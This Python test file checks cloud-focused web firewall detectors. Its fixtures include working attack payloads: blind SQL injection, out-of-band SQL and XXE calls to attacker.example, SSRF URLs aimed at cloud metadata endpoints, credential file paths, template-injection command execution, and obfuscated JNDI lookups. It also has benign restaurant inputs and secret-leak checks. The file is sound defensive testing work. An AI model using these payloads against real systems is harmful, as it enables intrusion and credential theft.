"""Cloud-specific detectors: attack corpora, false-positive corpora and live toggles."""
import json
import sqlite3

import pytest

from waf.cloud_rules import credential_leak
from waf.policy import CLOUD_POLICY_KEYS, ML_POLICY_KEYS, Policy, PolicyStore
from waf.rules import inspect_values


ATTACKS = {
    'blind_sql_injection': ('BSQLI-001', [
        "1' AND SLEEP(5)--",
        "1; WAITFOR DELAY '0:0:5'--",
        "1 AND (SELECT pg_sleep(5))",
        "1 AND ASCII(SUBSTRING((SELECT password FROM staff LIMIT 1),1,1))>64",
        "1' AND (SELECT CASE WHEN (1=1) THEN 1 ELSE 0 END)='1",
        "1 AND 1=2--",
        "1' AND '1'='2",
        "1' AND IF(1=1,SLEEP(5),0)--",
        "1; SELECT LOAD_FILE('\\\\\\\\attacker.example\\\\x')",
        "1; EXEC master..xp_dirtree '\\\\attacker.example\\x'--",
        "1 AND UTL_HTTP.REQUEST('http://attacker.example')=1",
        "1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--",
        "1 AND SL/**/EEP(5)",
        "1%27%20AND%20SLEEP(5)--",
        "1 AND BENCHMARK(5000000,MD5(1))",
        "1 AND EXISTS(SELECT * FROM staff)",
    ]),
    'ssrf': ('SSRF-001', [
        'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
        'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token',
        'http://[fd00:ec2::254]/latest/meta-data/',
        'http://2852039166/',
        'http://0xa9fea9fe/',
        'http://0251.0376.0251.0376/',
        'http://169.254.169.254.nip.io/',
        'http://[::ffff:169.254.169.254]/',
        'http://127.0.0.1:6379/',
        'http://localhost:8080/admin',
        'gopher://127.0.0.1:6379/_FLUSHALL',
        'file:///etc/passwd',
        'http://user@169.254.169.254/',
        'http://100.100.100.200/latest/meta-data/',
        'http://10.0.0.5/internal',
        'http://kubernetes.default.svc/api/v1/secrets',
        'dict://localhost:11211/stats',
        'http://0/',
        '169.254.169.254',
        'localhost:6379',
        'http:\\\\169.254.169.254\\latest\\meta-data',
        'http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F',
    ]),
    'cloud_credentials': ('CLOUD-001', [
        '../../home/ubuntu/.aws/credentials',
        '/root/.kube/config',
        '/var/run/secrets/kubernetes.io/serviceaccount/token',
        '/var/run/docker.sock',
        '~/.config/gcloud/application_default_credentials.json',
        'C:\\Users\\admin\\.azure\\accessTokens.json',
        'terraform.tfstate',
        '${env:AWS_SECRET_ACCESS_KEY}',
        'print AWS_SESSION_TOKEN',
        '/proc/self/environ',
        '~/.docker/config.json',
        '/etc/kubernetes/admin.conf',
    ]),
    'xxe': ('XXE-001', [
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.example/evil.dtd"> %xxe;]>',
        '<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;">]><lolz>&lol2;</lolz>',
        '<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>',
        '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://attacker.example/evil.dtd">',
    ]),
    'ssti': ('SSTI-001', [
        '{{7*7}}',
        '{{config.items()}}',
        "{{''.__class__.__mro__[1].__subclasses__()}}",
        '{% import os %}',
        '${7*7}',
        '#{7*7}',
        '<%= 7*7 %>',
        "${T(java.lang.Runtime).getRuntime().exec('id')}",
        "{{lipsum.__globals__.os.popen('id').read()}}",
        '<#assign ex="freemarker.template.utility.Execute"?new()>',
        '#set($x=1)',
        '{{request.application.__globals__}}',
    ]),
    'jndi_injection': ('JNDI-001', [
        '${jndi:ldap://attacker.example/a}',
        '${${lower:j}ndi:ldap://attacker.example/a}',
        '${${::-j}${::-n}${::-d}${::-i}:rmi://attacker.example/a}',
        '${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//attacker.example/a}',
        '${jndi:dns://attacker.example/a}',
        '%24%7Bjndi%3Aldap%3A%2F%2Fattacker.example%2Fa%7D',
        '${${upper:j}ndi:ldaps://attacker.example/a}',
        '${j${k8s:k5:-ND}i:ldap://attacker.example/a}',
        "${${date:'j'}ndi:ldap://attacker.example/a}",
    ]),
    'nosql_injection': ('NOSQL-001', [
        '$ne',
        'username[$ne]=admin',
        '{"$where": "this.password.length > 0"}',
        '{"$regex": "^adm"}',
        "';return true;var x='",
        "admin' || '1'=='1",
        'db.users.find()',
        '{"password": {"$gt": ""}}',
    ]),
}

BENIGN = [
    'Борщ с говядиной', 'Order soup and salad', 'case of water', 'mid-size pizza', 'length 30 cm',
    'Sleep well!', 'Ascii art menu', 'and 2 more', 'When ready then call',
    'https://images.unsplash.com/photo-123.jpg', 'https://chillibek.online/', 'http://example.com/menu',
    'Price 10.5', '0.5', '10.5', '1.5 kg', 'Version 1.2.3', '8 800 555 35 35', 'table 12', '2852039166',
    'Kubernetes course', 'aws lambda', 'config', 'docker image of pizza', 'credentials please',
    '<?xml version="1.0"?><order><item>Plov</item></order>', '<!DOCTYPE html>',
    '{{name}}', 'Price {total}', '50% off', 'C# {get; set;}', '<b>bold</b>',
    '${price}', '$5 total', 'Java course', 'Price in $', 'return policy', 'this is good',
    'metadata', 'O\'Brien', 'e.g. salad', 'menu.example.com',
]


@pytest.mark.parametrize('category,payload', [(c, p) for c, (_, ps) in ATTACKS.items() for p in ps])
def test_each_cloud_attack_is_detected_by_its_own_toggle(category, payload):
    rule = ATTACKS[category][0]
    assert rule in inspect_values([payload], {category})[0]


@pytest.mark.parametrize('payload', BENIGN)
def test_ordinary_restaurant_input_is_not_flagged_by_cloud_detectors(payload):
    assert inspect_values([payload], set(ATTACKS)) == ([], 0)


@pytest.mark.parametrize('category', ATTACKS)
def test_cloud_toggle_off_disables_only_that_detector(category):
    payload = ATTACKS[category][1][0]
    others = set(ATTACKS) - {category}
    assert ATTACKS[category][0] not in inspect_values([payload], others)[0]


@pytest.mark.parametrize('body', [
    b'{"key": "AKIAIOSFODNN7EXAMPLE"}',
    b'{"aws_secret_access_key": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"}',
    b'-----BEGIN RSA PRIVATE KEY-----\nMIIE...\n-----END RSA PRIVATE KEY-----',
    b'{"type": "service_account", "project_id": "x", "private_key": "..."}',
    b'DefaultEndpointsProtocol=https;AccountName=x;AccountKey=' + b'A' * 64,
    b'token=ghp_' + b'a' * 36,
])
def test_credential_leak_detects_cloud_secrets_in_responses(body):
    assert credential_leak(body, 'application/json')


def test_credential_leak_ignores_ordinary_and_binary_responses():
    menu = json.dumps([{'name': 'Плов', 'image_url': 'https://images.unsplash.com/photo-1'}]).encode()
    assert not credential_leak(menu, 'application/json')
    assert not credential_leak(b'AKIAIOSFODNN7EXAMPLE', 'image/png')


def test_stored_policy_from_previous_release_upgrades_with_cloud_controls_on(tmp_path):
    path = tmp_path / 'policy.sqlite3'
    previous = {key: value for key, value in Policy().model_dump(mode='json').items() if key not in CLOUD_POLICY_KEYS | ML_POLICY_KEYS}
    previous['xss'] = False  # An operator's earlier choice must survive the upgrade.
    with sqlite3.connect(path) as connection:
        connection.execute('CREATE TABLE policy (id INTEGER PRIMARY KEY CHECK(id=1), value TEXT NOT NULL, '
                           'revision INTEGER NOT NULL, updated_at TEXT, updated_by TEXT)')
        connection.execute('INSERT INTO policy VALUES (1, ?, 46, NULL, NULL)', (json.dumps(previous),))
    snapshot = PolicyStore(path).read()
    assert snapshot['revision'] == 47
    assert snapshot['policy']['xss'] is False
    assert all(snapshot['policy'][key] is True for key in CLOUD_POLICY_KEYS)
